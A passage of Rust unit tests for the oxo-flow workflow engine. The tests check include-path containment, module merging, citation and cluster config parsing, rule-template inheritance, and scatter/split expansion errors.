    std::fs::write(
        workdir.path().join("sub/mod2.oxoflow"),
        r#"[workflow]
name = "mod2"
version = "1.0.0"

[[include]]
path = "../legit.oxoflow"

[[rules]]
name = "mod2_rule"
output = ["mod2.txt"]
shell = "true"
"#,
    )
    .unwrap();

    let host = r#"
        [workflow]
        name = "host"

        [[include]]
        path = "sub/mod2.oxoflow"
    "#;
    let mut config: WorkflowConfig = toml::from_str(host).unwrap();
    config
        .resolve_includes(workdir.path())
        .expect("an in-tree nested `../` include must be accepted");
    assert!(
        config.rules.iter().any(|r| r.name == "legit_rule"),
        "the in-tree parent module's rules must merge: {:?}",
        config.rules.iter().map(|r| &r.name).collect::<Vec<_>>()
    );

    // Now the escape case: a nested module reaching ABOVE the workflow root.
    let root = tempfile::tempdir().unwrap();
    let workdir2 = root.path().join("wf");
    std::fs::create_dir_all(workdir2.join("sub")).unwrap();
    std::fs::write(
        root.path().join("outside.oxoflow"),
        "[workflow]\nname = \"outside\"\n",
    )
    .unwrap();
    std::fs::write(
        workdir2.join("sub/mod3.oxoflow"),
        r#"[workflow]
name = "mod3"
version = "1.0.0"

[[include]]
path = "../../outside.oxoflow"
"#,
    )
    .unwrap();
    let host2 = r#"
        [workflow]
        name = "host2"

        [[include]]
        path = "sub/mod3.oxoflow"
    "#;
    let mut config2: WorkflowConfig = toml::from_str(host2).unwrap();
    let err = config2
        .resolve_includes(&workdir2)
        .expect_err("a nested include escaping the workflow root must be refused");
    assert!(
        err.to_string().contains("escapes the workflow directory"),
        "{err}"
    );
}

/// Issue #1285 review P2-b: the path-alias containment applies to repo
/// includes too. A pinned module whose `path` aliases out of the module
/// cache must be REFUSED, never silently read. Uses a pinned local `file://`
/// repo (network-free) whose `path` is an absolute alias to a real, readable
/// file outside the checkout — join semantics replace the checkout base with
/// the absolute path, so absent the gate the module silently reads and merges
/// a file it must not reach.
#[test]
fn resolve_includes_repo_path_escaping_cache_is_refused() {
    let outside = tempfile::tempdir().unwrap();
    let escaped = outside.path().join("escaped.oxoflow");
    std::fs::write(
        &escaped,
        r#"[workflow]
name = "escaped"
version = "1.0.0"

[[rules]]
name = "escaped_rule"
output = ["escaped.txt"]
shell = "true"
"#,
    )
    .unwrap();

    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path().join("repo_src");
    std::fs::create_dir_all(&repo).unwrap();
    std::fs::write(
        repo.join("real.oxoflow"),
        r#"[workflow]
name = "real"
version = "1.0.0"

[[rules]]
name = "real_rule"
output = ["real.txt"]
shell = "true"
"#,
    )
    .unwrap();
    let git = |args: &[&str]| {
        std::process::Command::new("git")
            .args(args)
            .current_dir(&repo)
            .output()
            .unwrap();
    };
    git(&["init"]);
    git(&["config", "user.email", "t@t"]);
    git(&["config", "user.name", "t"]);
    git(&["add", "real.oxoflow"]);
    git(&["commit", "-m", "real"]);
    git(&["tag", "v1.0.0"]);

    // `path` is an absolute alias — it must not read the out-of-cache file.
    let host = format!(
        r#"[workflow]
name = "host_escape"
version = "1.0.0"

[[include]]
repo = "file://{}"
ref = "v1.0.0"
path = "{}"

[[rules]]
name = "use_escape"
output = ["u.txt"]
shell = "true"
"#,
        repo.display(),
        escaped.display()
    );
    let wf = dir.path().join("host_escape.oxoflow");
    std::fs::write(&wf, host).unwrap();

    let err = WorkflowConfig::from_file(&wf)
        .expect_err("a repo `path` escaping the module cache must be refused");
    let msg = err.to_string();
    assert!(
        msg.contains("escapes the module cache"),
        "expected the cache-escape refusal, got: {msg}"
    );
}

/// Issue #1285 review P2: a pinned module's OWN nested LOCAL include must be
/// containment-checked against the pinned checkout, not the host workflow
/// root. The module file lives under the module cache, so a legitimate
/// sibling local include inside the same checkout would otherwise be refused
/// "escapes the workflow directory". The per-branch containment root must be
/// the checkout for the repo branch while the local branch keeps host root.
#[test]
fn resolve_includes_repo_module_local_sibling_is_accepted() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path().join("repo_src");
    std::fs::create_dir_all(repo.join("sub")).unwrap();
    let sibling = "[workflow]\nname = \"sibling\"\nversion = \"1.0.0\"\n\n\
[[rules]]\nname = \"sibling_rule\"\noutput = [\"sibling.txt\"]\nshell = \"true\"\n";
    std::fs::write(repo.join("sub/sibling.oxoflow"), sibling).unwrap();
    let wrapper = "[workflow]\nname = \"wrapper\"\nversion = \"1.0.0\"\n\n\
[[include]]\npath = \"sub/sibling.oxoflow\"\n\n\
[[rules]]\nname = \"wrap\"\ninput = [\"sibling.txt\"]\noutput = [\"wrap.txt\"]\nshell = \"true\"\n";
    std::fs::write(repo.join("wrapper.oxoflow"), wrapper).unwrap();
    let git = |args: &[&str]| {
        std::process::Command::new("git")
            .args(args)
            .current_dir(&repo)
            .output()
            .unwrap();
    };
    git(&["init"]);
    git(&["config", "user.email", "t@t"]);
    git(&["config", "user.name", "t"]);
    git(&["add", "."]);
    git(&["commit", "-m", "mod"]);
    git(&["tag", "v1.0.0"]);

    let host = format!(
        "[workflow]\nname = \"host\"\nversion = \"1.0.0\"\n\n\
[[include]]\nrepo = \"file://{}\"\nref = \"v1.0.0\"\npath = \"wrapper.oxoflow\"\n\n\
[[rules]]\nname = \"use\"\ninput = [\"wrap.txt\"]\noutput = [\"use.txt\"]\nshell = \"true\"\n",
        repo.display()
    );
    let wf = dir.path().join("host.oxoflow");
    std::fs::write(&wf, host).unwrap();

    let config = WorkflowConfig::from_file(&wf)
        .expect("a pinned module's sibling local include must be accepted");
    assert!(
        config.rules.iter().any(|r| r.name == "sibling_rule"),
        "the sibling local include inside the checkout must merge its rules"
    );
}

#[test]
fn resolve_includes_merge_sample_groups() {
    let dir = tempfile::tempdir().unwrap();

    // Module declares its own sample domain — the host file has none.
    let included_content = r#"
        [workflow]
        name = "germline-module"

        [[sample_groups]]
        name = "all"
        samples = ["S1", "S2"]

        [[rules]]
        name = "align"
        input = ["reads/{sample}_R1.fastq"]
        output = ["aligned/{sample}.sam.txt"]
        shell = "cat {input[0]} > {output[0]}"
    "#;
    std::fs::write(dir.path().join("germline.oxoflow"), included_content).unwrap();

    let main_content = r#"
        [workflow]
        name = "main"

        [[include]]
        path = "germline.oxoflow"
        namespace = "germline"
    "#;

    let mut config: WorkflowConfig = toml::from_str(main_content).unwrap();
    config.resolve_includes(dir.path()).unwrap();

    // The module's group reaches the host config, so {sample} can bind.
    assert_eq!(config.sample_groups.len(), 1);
    assert_eq!(config.sample_groups[0].name, "all");
    assert_eq!(config.sample_groups[0].samples, vec!["S1", "S2"]);
}

#[test]
fn resolve_includes_dedup_identical_module_sample_groups() {
    let dir = tempfile::tempdir().unwrap();

    // Host and module declare the SAME group with identical content —
    // dedup keeps one copy with a warning (issue #823 semantics).
    let included_content = r#"
        [workflow]
        name = "germline-module"

        [[sample_groups]]
        name = "all"
        samples = ["S1", "S2"]

        [[rules]]
        name = "align"
        shell = "true"
    "#;
    std::fs::write(dir.path().join("germline.oxoflow"), included_content).unwrap();

    let main_content = r#"
        [workflow]
        name = "main"

        [[sample_groups]]
        name = "all"
        samples = ["S1", "S2"]

        [[include]]
        path = "germline.oxoflow"
        namespace = "germline"
    "#;

    let mut config: WorkflowConfig = toml::from_str(main_content).unwrap();
    config.resolve_includes(dir.path()).unwrap();

    assert_eq!(config.sample_groups.len(), 1);
    assert_eq!(config.sample_groups[0].samples, vec!["S1", "S2"]);
}

#[test]
fn resolve_includes_error_conflicting_module_sample_groups() {
    let dir = tempfile::tempdir().unwrap();

    // Same group name, different samples — expansion would collide on the
    // same instance/output paths, so this is a config error.
    let included_content = r#"
        [workflow]
        name = "germline-module"

        [[sample_groups]]
        name = "all"
        samples = ["S1", "S2"]

        [[rules]]
        name = "align"
        shell = "true"
    "#;
    std::fs::write(dir.path().join("germline.oxoflow"), included_content).unwrap();

    let main_content = r#"
        [workflow]
        name = "main"

        [[sample_groups]]
        name = "all"
        samples = ["HOST1"]

        [[include]]
        path = "germline.oxoflow"
        namespace = "germline"
    "#;

    let mut config: WorkflowConfig = toml::from_str(main_content).unwrap();
    let err = config
        .resolve_includes(dir.path())
        .expect_err("conflicting sample-group declarations must be a config error");
    let message = err.to_string();
    assert!(
        message.contains("conflicting duplicate sample group"),
        "error should name the conflict, got: {message}"
    );
    // Both sides named so the user can fix the right declaration.
    assert!(
        message.contains("HOST1") && message.contains("S1"),
        "error should show both declarations, got: {message}"
    );
}

#[test]
fn resolve_includes_merge_module_pairs() {
    let dir = tempfile::tempdir().unwrap();

    // Module declares [[pairs]] for its own {pair_id} fan-out.
    let included_content = r#"
        [workflow]
        name = "pairing-module"

        [[pairs]]
        pair_id = "P01"
        experiment = "T1"
        control = "N1"

        [[rules]]
        name = "call"
        input = ["{experiment}.bam", "{control}.bam"]
        output = ["calls/{pair_id}.vcf"]
        shell = "true"
    "#;
    std::fs::write(dir.path().join("pairing.oxoflow"), included_content).unwrap();

    let main_content = r#"
        [workflow]
        name = "main"

        [[include]]
        path = "pairing.oxoflow"
        namespace = "m"
    "#;

    let mut config: WorkflowConfig = toml::from_str(main_content).unwrap();
    config.resolve_includes(dir.path()).unwrap();

    assert_eq!(config.pairs.len(), 1);
    assert_eq!(config.pairs[0].pair_id, "P01");
}

#[test]
fn resolve_includes_sample_pattern_module_ignored() {
    let dir = tempfile::tempdir().unwrap();

    // A module's sample_pattern is a filesystem scan owned by the host —
    // it is not merged (host declares none, so the field stays None).
    let included_content = r#"
        [workflow]
        name = "scan-module"
        sample_pattern = "reads/{sample}_R1.fastq"

        [[rules]]
        name = "step"
        shell = "true"
    "#;
    std::fs::write(dir.path().join("scan.oxoflow"), included_content).unwrap();

    let main_content = r#"
        [workflow]
        name = "main"

        [[include]]
        path = "scan.oxoflow"
        namespace = "m"
    "#;

    let mut config: WorkflowConfig = toml::from_str(main_content).unwrap();
    config.resolve_includes(dir.path()).unwrap();

    assert!(config.workflow.sample_pattern.is_none());
    assert!(
        config.sample_groups.is_empty(),
        "no host-side scan ran, so no auto-discovered group"
    );
}

#[test]
fn parse_citation_info() {
    let toml_str = r#"
        [workflow]
        name = "test"

        [citation]
        doi = "10.1234/test"
        url = "https://github.com/example/test"
        authors = ["Alice", "Bob"]
        title = "My Workflow Paper"
    "#;
    let config = WorkflowConfig::parse(toml_str).unwrap();
    let citation = config.citation.unwrap();
    assert_eq!(citation.doi.as_deref(), Some("10.1234/test"));
    assert_eq!(
        citation.url.as_deref(),
        Some("https://github.com/example/test")
    );
    assert_eq!(
        citation.authors,
        vec![CitationAuthor::plain("Alice"), CitationAuthor::plain("Bob")]
    );
    assert_eq!(citation.title.as_deref(), Some("My Workflow Paper"));
}

#[test]
fn parse_citation_extended_fields_and_structured_authors() {
    let toml_str = r#"
        [workflow]
        name = "test"

        [citation]
        title = "My Workflow Paper"
        authors = [
            "Alice Plain",
            { family_names = "Wang", given_names = "Shixiang", orcid = "https://orcid.org/0000-0001-9855-7357", affiliation = "Traitome", email = "a@example.org" },
        ]
        repository_code = "https://github.com/example/test"
        version = "1.2.3"
        date_released = "2026-12-14"
        license = "MIT"
        keywords = ["bioinformatics", "pipeline"]
        abstract = "A short abstract."
        type = "software"
    "#;
    let config = WorkflowConfig::parse(toml_str).unwrap();
    let citation = config.citation.unwrap();
    assert_eq!(
        citation.repository_code.as_deref(),
        Some("https://github.com/example/test")
    );
    assert_eq!(citation.version.as_deref(), Some("1.2.3"));
    assert_eq!(citation.date_released.as_deref(), Some("2026-12-14"));
    assert_eq!(citation.license.as_deref(), Some("MIT"));
    assert_eq!(citation.keywords, vec!["bioinformatics", "pipeline"]);
    assert_eq!(citation.r#abstract.as_deref(), Some("A short abstract."));
    assert_eq!(citation.r#type.as_deref(), Some("software"));
    assert_eq!(citation.authors.len(), 2);
    assert_eq!(citation.authors[0], CitationAuthor::plain("Alice Plain"));
    match &citation.authors[1] {
        CitationAuthor::Structured(a) => {
            assert_eq!(a.family_names.as_deref(), Some("Wang"));
            assert_eq!(a.given_names.as_deref(), Some("Shixiang"));
            assert_eq!(
                a.orcid.as_deref(),
                Some("https://orcid.org/0000-0001-9855-7357")
            );
            assert_eq!(a.affiliation.as_deref(), Some("Traitome"));
            assert_eq!(a.email.as_deref(), Some("a@example.org"));
            assert!(a.name.is_none());
        }
        other => panic!("expected structured author, got {other:?}"),
    }
}

#[test]
fn citation_defaults_to_none() {
    let config = WorkflowConfig::parse(MINIMAL_WORKFLOW).unwrap();
    assert!(config.citation.is_none());
}

#[test]
fn parse_cluster_profile() {
    let toml_str = r#"
        [workflow]
        name = "test"

        [cluster]
        backend = "slurm"
        partition = "gpu"
        account = "proj123"
        extra_args = ["--exclusive", "--gres=gpu:1"]
    "#;
    let config = WorkflowConfig::parse(toml_str).unwrap();
    let cluster = config.cluster.unwrap();
    assert_eq!(cluster.backend.as_deref(), Some("slurm"));
    assert_eq!(cluster.partition.as_deref(), Some("gpu"));
    assert_eq!(cluster.account.as_deref(), Some("proj123"));
    assert_eq!(cluster.extra_args, vec!["--exclusive", "--gres=gpu:1"]);
}

#[test]
fn cluster_defaults_to_none() {
    let config = WorkflowConfig::parse(MINIMAL_WORKFLOW).unwrap();
    assert!(config.cluster.is_none());
}

#[test]
fn parse_resource_budget() {
    let toml_str = r#"
        [workflow]
        name = "test"

        [resource_budget]
        max_threads = 64
        max_memory = "256G"
        max_jobs = 10
    "#;
    let config = WorkflowConfig::parse(toml_str).unwrap();
    let budget = config.resource_budget.unwrap();
    assert_eq!(budget.max_threads, Some(64));
    assert_eq!(budget.max_memory.as_deref(), Some("256G"));
    assert_eq!(budget.max_jobs, Some(10));
}

#[test]
fn resource_budget_defaults_to_none() {
    let config = WorkflowConfig::parse(MINIMAL_WORKFLOW).unwrap();
    assert!(config.resource_budget.is_none());
}

#[test]
fn parse_format_version_in_workflow_meta() {
    let toml_str = r#"
        [workflow]
        name = "test"
        format_version = "1.0"
    "#;
    let config = WorkflowConfig::parse(toml_str).unwrap();
    assert_eq!(config.workflow.format_version.as_deref(), Some("1.0"));
}

#[test]
fn format_version_defaults_to_none() {
    let config = WorkflowConfig::parse(MINIMAL_WORKFLOW).unwrap();
    assert!(config.workflow.format_version.is_none());
}

#[test]
fn workflow_state_lifecycle() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"
        [[rules]]
        name = "step1"
        input = ["a.txt"]
        output = ["b.txt"]
        shell = "cat a.txt > b.txt"
    "#;
    let config = WorkflowConfig::parse(toml).unwrap();
    let parsed = WorkflowState::new(config);
    assert_eq!(parsed.config().workflow.name, "test");
    let validated = parsed.validate().unwrap();
    assert_eq!(validated.config().workflow.name, "test");
    let ready = validated.prepare().unwrap();
    assert_eq!(ready.config().workflow.name, "test");
}

#[test]
fn validate_reference_valid_path() {
    let warnings = WorkflowConfig::validate_reference("ref.fa");
    assert!(warnings.is_empty() || warnings.iter().all(|w| w.contains("index")));
}

#[test]
fn validate_reference_invalid_extension() {
    let warnings = WorkflowConfig::validate_reference("ref.txt");
    assert!(warnings.iter().any(|w| w.contains("recognized extension")));
}

#[test]
fn validate_sample_sheet_valid() {
    let csv = "sample_id,fastq_r1,fastq_r2\nS1,s1_R1.fq.gz,s1_R2.fq.gz\nS2,s2_R1.fq.gz,s2_R2.fq.gz";
    let warnings = WorkflowConfig::validate_sample_sheet(csv);
    assert!(warnings.is_empty());
}

#[test]
fn validate_sample_sheet_empty() {
    let warnings = WorkflowConfig::validate_sample_sheet("");
    assert!(warnings.iter().any(|w| w.contains("empty")));
}

#[test]
fn validate_sample_sheet_duplicates() {
    let csv = "sample_id,fastq\nS1,a.fq\nS1,b.fq";
    let warnings = WorkflowConfig::validate_sample_sheet(csv);
    assert!(warnings.iter().any(|w| w.contains("Duplicate")));
}

#[test]
fn min_version_gates_older_engines() {
    // Issue #469: the workflow's declared minimum engine version is
    // enforced at parse time — an older engine refuses to load.
    let toml = r#"
[workflow]
name = "t"
version = "1.0"
min_version = "99.0.0"

[[rules]]
name = "r"
shell = "true"
"#;
    let err = WorkflowConfig::parse(toml).unwrap_err();
    assert!(
        err.to_string().contains("requires oxo-flow >= 99.0.0"),
        "{err}"
    );

    let toml = toml.replace("99.0.0", "0.1");
    WorkflowConfig::parse(&toml).expect("an older min_version loads fine");
}

#[test]
fn min_version_accepts_two_component_declaration() {
    let toml = r#"
[workflow]
name = "t"
version = "1.0"
min_version = "0.20"

[[rules]]
name = "r"
shell = "true"
"#;
    WorkflowConfig::parse(toml).expect("two-component min_version == 0.20.0");
}

#[test]
fn rule_name_newtype() {
    let rn = RuleName::from("align");
    assert_eq!(rn.to_string(), "align");
    assert_eq!(rn, RuleName("align".to_string()));
}

#[test]
fn wildcard_pattern_newtype() {
    let wp = WildcardPattern::from("{sample}.bam");
    assert_eq!(wp.to_string(), "{sample}.bam");
}

#[test]
fn genome_build_in_workflow_meta() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"
        genome_build = "GRCh38"
    "#;
    let config = WorkflowConfig::parse(toml).unwrap();
    assert_eq!(config.workflow.genome_build.as_deref(), Some("GRCh38"));
}

#[test]
fn reference_database_display() {
    let db = ReferenceDatabase {
        name: "GRCh38".to_string(),
        version: Some("p14".to_string()),
        source: None,
        checksum: None,
        accessed_date: None,
    };
    assert_eq!(db.to_string(), "GRCh38 vp14");
}

#[test]
fn reference_database_default() {
    let db = ReferenceDatabase::default();
    assert!(db.name.is_empty());
    assert!(db.version.is_none());
}

#[test]
fn parse_workflow_with_reference_db() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[reference_db]]
        name = "GRCh38"
        version = "p14"
        source = "https://ftp.ncbi.nlm.nih.gov/genomes/all/GCA/000/001/405/GCA_000001405.15_GRCh38/GCA_000001405.15_GRCh38_genomic.fna.gz"
        checksum = "sha256:abc123"

        [[reference_db]]
        name = "dbSNP"
        version = "b156"

        [[rules]]
        name = "align"
        input = ["reads.fastq"]
        output = ["aligned.bam"]
        shell = "bwa mem ref.fa reads.fastq > aligned.bam"
    "#;
    let config = WorkflowConfig::parse(toml).unwrap();
    assert_eq!(config.reference_databases.len(), 2);
    assert_eq!(config.reference_databases[0].name, "GRCh38");
    assert_eq!(
        config.reference_databases[1].version,
        Some("b156".to_string())
    );
}

#[test]
fn resolve_rule_templates_basic() {
    let mut rules = vec![
        crate::rule::Rule {
            name: "base_align".to_string(),
            threads: Some(16),
            memory: Some("32G".to_string()),
            environment: crate::rule::EnvironmentSpec {
                docker: Some("biocontainers/bwa:0.7.17".to_string()),
                ..Default::default()
            },
            tags: vec!["alignment".to_string()],
            retries: 2,
            ..Default::default()
        },
        crate::rule::Rule {
            name: "align_sample".to_string(),
            extends: Some("base_align".to_string()),
            input: vec!["reads.fq".to_string()].into(),
            output: vec!["aligned.bam".to_string()].into(),
            shell: Some("bwa mem ref.fa {input} > {output}".to_string()),
            ..Default::default()
        },
    ];

    resolve_rule_templates(&mut rules).unwrap();

    let child = &rules[1];
    assert_eq!(child.threads, Some(16));
    assert_eq!(child.memory.as_deref(), Some("32G"));
    assert_eq!(
        child.environment.docker.as_deref(),
        Some("biocontainers/bwa:0.7.17")
    );
    assert_eq!(child.tags, vec!["alignment"]);
    assert_eq!(child.retries, 2);
    // Shell should NOT be inherited (it's set on the child)
    assert_eq!(
        child.shell.as_deref(),
        Some("bwa mem ref.fa {input} > {output}")
    );
}

#[test]
fn parse_applies_rule_templates_before_validation() {
    let toml = r#"
        [workflow]
        name = "extends_load_path"

        [[rules]]
        name = "base"
        threads = 16
        tags = ["alignment"]
        retries = 2

        [[rules]]
        name = "child"
        extends = "base"
        input = ["reads.fq"]
        output = ["aligned.bam"]
        shell = "bwa mem ref.fa {input} > {output}"
    "#;

    let config = WorkflowConfig::parse(toml).expect("workflow with extends must parse");
    let child = config
        .rules
        .iter()
        .find(|rule| rule.name == "child")
        .expect("child rule");

    assert_eq!(child.threads, Some(16));
    assert_eq!(child.tags, vec!["alignment"]);
    assert_eq!(child.retries, 2);
}

#[test]
fn resolve_rule_templates_uses_multilevel_resolved_values() {
    let mut rules = vec![
        crate::rule::Rule {
            name: "grandparent".to_string(),
            threads: Some(32),
            tags: vec!["inherited".to_string()],
            ..Default::default()
        },
        crate::rule::Rule {
            name: "parent".to_string(),
            extends: Some("grandparent".to_string()),
            ..Default::default()
        },
        crate::rule::Rule {
            name: "child".to_string(),
            extends: Some("parent".to_string()),
            ..Default::default()
        },
    ];

    resolve_rule_templates(&mut rules).unwrap();

    assert_eq!(rules[2].threads, Some(32));
    assert_eq!(rules[2].tags, vec!["inherited"]);
}

#[test]
fn resolve_rule_templates_override() {
    let mut rules = vec![
        crate::rule::Rule {
            name: "base".to_string(),
            threads: Some(16),
            memory: Some("32G".to_string()),
            ..Default::default()
        },
        crate::rule::Rule {
            name: "child".to_string(),
            extends: Some("base".to_string()),
            threads: Some(8), // Override
            ..Default::default()
        },
    ];

    resolve_rule_templates(&mut rules).unwrap();

    let child = &rules[1];
    assert_eq!(child.threads, Some(8)); // Kept child's value
    assert_eq!(child.memory.as_deref(), Some("32G")); // Inherited
}

#[test]
fn resolve_rule_templates_missing_base() {
    let mut rules = vec![crate::rule::Rule {
        name: "child".to_string(),
        extends: Some("nonexistent".to_string()),
        ..Default::default()
    }];

    let result = resolve_rule_templates(&mut rules);
    assert!(result.is_err());
    assert!(result.unwrap_err().to_string().contains("does not exist"));
}

#[test]
fn resolve_rule_templates_circular() {
    let mut rules = vec![
        crate::rule::Rule {
            name: "a".to_string(),
            extends: Some("b".to_string()),
            ..Default::default()
        },
        crate::rule::Rule {
            name: "b".to_string(),
            extends: Some("a".to_string()),
            ..Default::default()
        },
    ];

    let result = resolve_rule_templates(&mut rules);
    assert!(result.is_err());
    assert!(result.unwrap_err().to_string().contains("circular"));
}

// ── Transform Operator Tests ───────────────────────────────────────────────

#[test]
fn parse_transform_with_split_by_values() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[rules]]
        name = "parallel_qc"
        input = ["sample.bam"]
        threads = 4

        [rules.transform.split]
        by = "chr"
        values = ["chr1", "chr2", "chr3"]

        [rules.transform]
        map = "samtools view -b {input} {chr} > qc/{chr}.bam"
    "#;
    let config = WorkflowConfig::parse(toml).unwrap();
    let rule = &config.rules[0];
    let transform = rule.transform.as_ref().unwrap();
    assert_eq!(transform.split.by, "chr");
    assert_eq!(
        transform.split.values,
        vec!["chr1".to_string(), "chr2".to_string(), "chr3".to_string()]
    );
    assert_eq!(
        transform.map,
        "samtools view -b {input} {chr} > qc/{chr}.bam"
    );
    assert!(transform.combine.is_none());
}

#[test]
fn parse_transform_with_values_from() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [config]
        chromosomes = ["chr1", "chr2"]

        [[rules]]
        name = "variant_calling"
        input = ["sample.bam"]
        output = ["sample.vcf.gz"]

        [rules.transform.split]
        by = "chr"
        values_from = "config.chromosomes"

        [rules.transform]
        map = "call {input} {chr}"

        [rules.transform.combine]
        shell = "merge {chunks} > {output}"
    "#;
    let config = WorkflowConfig::parse(toml).unwrap();
    let rule = &config.rules[0];
    let transform = rule.transform.as_ref().unwrap();
    assert_eq!(
        transform.split.values_from,
        Some("config.chromosomes".to_string())
    );
    let combine = transform.combine.as_ref().unwrap();
    assert_eq!(combine.shell, Some("merge {chunks} > {output}".to_string()));
}

#[test]
fn parse_transform_with_aggregate_combine() {
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [[rules]]
        name = "collect_stats"
        input = ["data.txt"]

        [rules.transform.split]
        by = "chunk"
        n = "5"

        [rules.transform]
        map = "process {input} > .oxo-flow/chunks/{chunk}.txt"

        [rules.transform.combine]
        aggregate = true
        method = "concat"
    "#;
    let config = WorkflowConfig::parse(toml).unwrap();
    let rule = &config.rules[0];
    let transform = rule.transform.as_ref().unwrap();
    assert_eq!(transform.split.n, Some("5".to_string()));
    let combine = transform.combine.as_ref().unwrap();
    assert!(combine.aggregate);
    assert_eq!(combine.method, Some("concat".to_string()));
}

#[test]
fn resolve_split_values_from_config() {
    let config = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "test"

        [config]
        chromosomes = ["chr1", "chr2", "chr3"]

        [[rules]]
        name = "test_rule"
        shell = "echo test"
    "#,
    )
    .unwrap();

    let split = crate::rule::SplitConfig {
        by: "chr".to_string(),
        values: vec![], // empty, use values_from
        values_from: Some("config.chromosomes".to_string()),
        n: None,
        glob: None,
    };

    let values = config.resolve_split_values("test_rule", &split).unwrap();
    assert_eq!(
        values,
        vec!["chr1".to_string(), "chr2".to_string(), "chr3".to_string()]
    );
}

#[test]
fn resolve_split_values_direct() {
    let config = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "test"

        [[rules]]
        name = "test_rule"
        shell = "echo test"
    "#,
    )
    .unwrap();

    let split = crate::rule::SplitConfig {
        by: "chr".to_string(),
        values: vec!["chr1".to_string(), "chr2".to_string()],
        values_from: None,
        n: None,
        glob: None,
    };

    let values = config.resolve_split_values("test_rule", &split).unwrap();
    assert_eq!(values, vec!["chr1".to_string(), "chr2".to_string()]);
}

#[test]
fn resolve_split_values_rejects_invalid_n_instead_of_single_chunk_fallback() {
    let config = WorkflowConfig::parse(
        r#"
        [workflow]
        name = "test"

        [[rules]]
        name = "test_rule"
        shell = "echo test"
        "#,
    )
    .unwrap();

    let split = crate::rule::SplitConfig {
        by: "chr".to_string(),
        values: Vec::new(),
        values_from: None,
        n: Some("chr1".to_string()),
        glob: None,
    };

    let err = config
        .resolve_split_values("test_rule", &split)
        .unwrap_err();
    let message = err.to_string();
    assert!(message.contains("split.n"), "{message}");
    assert!(message.contains("chr1"), "{message}");
    assert!(message.contains("test_rule"), "{message}");
}

/// Issue #1669: scatter instances carry `wildcard.<scatter_var>` raw in
/// `when` (the scatter expansion does not bake/filter it like the
/// pair/group/values branches), so `when_condition_false` must resolve the
/// predicate against the instance's merged bindings — the same scope the
/// executor uses at runtime.
#[test]
fn scatter_wildcard_when_evaluates_against_instance_bindings() {
    let toml = r#"
        [workflow]
        name = "scatter_when"

        [[rules]]
        name = "per_chr"
        input = ["in.txt"]
        output = ["out/{chr}.txt"]
        when = "wildcard.chr == 'chr1'"
        shell = "touch {output}"

        [rules.scatter]
        variable = "chr"
        values = ["chr1", "chr2"]
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    let wildcard_values = config.config_placeholder_values();
    let chr1 = config.get_rule("per_chr_chr1").expect("chr1 instance");
    let chr2 = config.get_rule("per_chr_chr2").expect("chr2 instance");
    assert!(
        !config.when_condition_false(chr1, &wildcard_values),
        "chr1 matches the wildcard predicate and must not be when-false"
    );
    assert!(
        config.when_condition_false(chr2, &wildcard_values),
        "chr2 does not match the wildcard predicate and must be when-false"
    );
    assert_eq!(
        config
            .instance_bindings("per_chr_chr1")
            .get("chr")
            .map(String::as_str),
        Some("chr1")
    );
}

#[test]
fn expand_scatter_rejects_empty_value_domain() {
    let toml = r#"
        [workflow]
        name = "empty_scatter"

        [[rules]]
        name = "per_chunk"
        input = ["sample.bam"]
        output = ["chunks/{chunk}.bam"]
        shell = "process {input} > {output}"

        [rules.scatter]
        variable = "chunk"
        values = []
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    let err = config.expand_wildcards().unwrap_err();
    let message = err.to_string();
    assert!(message.contains("empty value domain"), "{message}");
    assert!(message.contains("per_chunk"), "{message}");
    assert!(message.contains("chunk"), "{message}");
}

// ── Issue #1153 WF-02: degenerate scatter/split domains fail closed ──────
// One core test per degenerate input; the CLI integration suite
// (`crates/oxo-flow-cli/tests/degenerate_domains.rs`) pins the same inputs
// to a non-zero process exit with the diagnostic text.

/// Parse + defaults + expand helper: expect a Validation error containing
/// every needle.
fn expand_err_containing(toml: &str, needles: &[&str]) -> String {
    let mut config = WorkflowConfig::parse(toml).expect("workflow parses");
    config.apply_defaults();
    let err = config
        .expand_wildcards()
        .expect_err("expansion must fail closed");
    let message = err.to_string();
    for needle in needles {
        assert!(message.contains(needle), "missing {needle:?} in: {message}");
    }
    message
}

#[test]
fn expand_scatter_rejects_empty_variable() {
    expand_err_containing(
        r#"
        [workflow]
        name = "empty_scatter_variable"

        [[rules]]
        name = "per"
        input = ["sample.txt"]
        output = ["out/a.bam"]
        shell = "cp {input} {output}"

        [rules.scatter]
        variable = ""
        values = ["a", "b"]
        "#,
        &["scatter rule 'per'", "empty scatter variable"],
    );
}

#[test]
fn expand_rejects_empty_sample_group_domain() {
    expand_err_containing(
        r#"
        [workflow]
        name = "empty_sample_group"

        [[sample_groups]]
        name = "cohort"
        samples = []

        [[rules]]
        name = "per_sample"
        input = ["raw/{sample}.txt"]
        output = ["out/{sample}.txt"]
        shell = "cp {input} {output}"
        "#,
        &[
            "rule 'per_sample'",
            "{sample}",
            "no sample/pair domain produced any instance",
        ],
    );
}

#[test]
fn expand_rejects_zero_match_sample_pattern_domain() {
    // No files exist for the declared pattern, so the discovered domain is
    // empty. Lint/validate tolerate an unmounted tree, but planning cannot.
    expand_err_containing(
        r#"
        [workflow]
        name = "zero_match_sample_pattern"
        sample_pattern = "data/{sample}.txt"

        [[rules]]
        name = "per_sample"
        input = ["{sample}.txt"]
        output = ["out/{sample}.txt"]
        shell = "cp {input} {output}"
        "#,
        &[
            "rule 'per_sample'",
            "{sample}",
            "no sample/pair domain produced any instance",
        ],
    );
}

#[test]
fn expand_transform_rejects_empty_split_by() {
    expand_err_containing(
        r#"
        [workflow]
        name = "empty_split_by"

        [[rules]]
        name = "chunked"
        input = ["sample.bam"]
        output = ["merged.vcf"]

        [rules.transform.split]
        by = ""
        values = ["a", "b"]

        [rules.transform]
        map = "call {input}"

        [rules.transform.combine]
        shell = "cat {chunks} > {output}"
        "#,
